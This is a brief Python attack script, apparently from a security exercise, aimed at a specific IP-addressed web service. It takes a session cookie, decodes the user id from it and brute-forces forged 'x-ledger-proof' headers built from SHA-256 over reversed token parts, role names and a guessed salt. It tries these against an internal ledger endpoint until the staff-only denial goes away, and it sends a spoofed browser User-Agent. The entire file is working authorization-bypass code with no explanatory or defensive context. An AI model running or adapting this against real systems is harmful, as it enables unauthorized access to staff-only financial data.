import hashlib, urllib.request, urllib.error, base64, json, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
pay, sig = lsid.split('.')
payload_json = base64.urlsafe_b64decode(pay+'='*(-len(pay)%4)).decode()
uid = json.loads(payload_json)['uid']
def proof(chal, caps, salt="lumora-ledger-v1"):
    capStr=",".join(sorted(caps))
    return hashlib.sha256((chal[::-1]+"|"+capStr+"|"+salt).encode()).hexdigest()
chals={"full_lsid":lsid,"payload":pay,"sig":sig,"payload_json":payload_json,"uid":uid}
capss=[[],["customer"],["user"],["buyer"]]
def get(hdr):
    r=urllib.request.Request(B+"/api/internal/ledger", headers={"User-Agent":UA,"Cookie":"lsid="+lsid,"x-ledger-proof":hdr})
    try:
        with urllib.request.urlopen(r, timeout=30) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
for cname,chal in chals.items():
    for caps in capss:
        p=proof(chal,caps)
        st,body=get(p)
        mark="OK?" if ("staff scope required" not in body) else ""
        print(cname, caps, "->", st, body[:120].replace('\n',' '), mark, flush=True)
        if mark:
            print("FOUND PROOF", cname, caps, p); raise SystemExit
print("done")
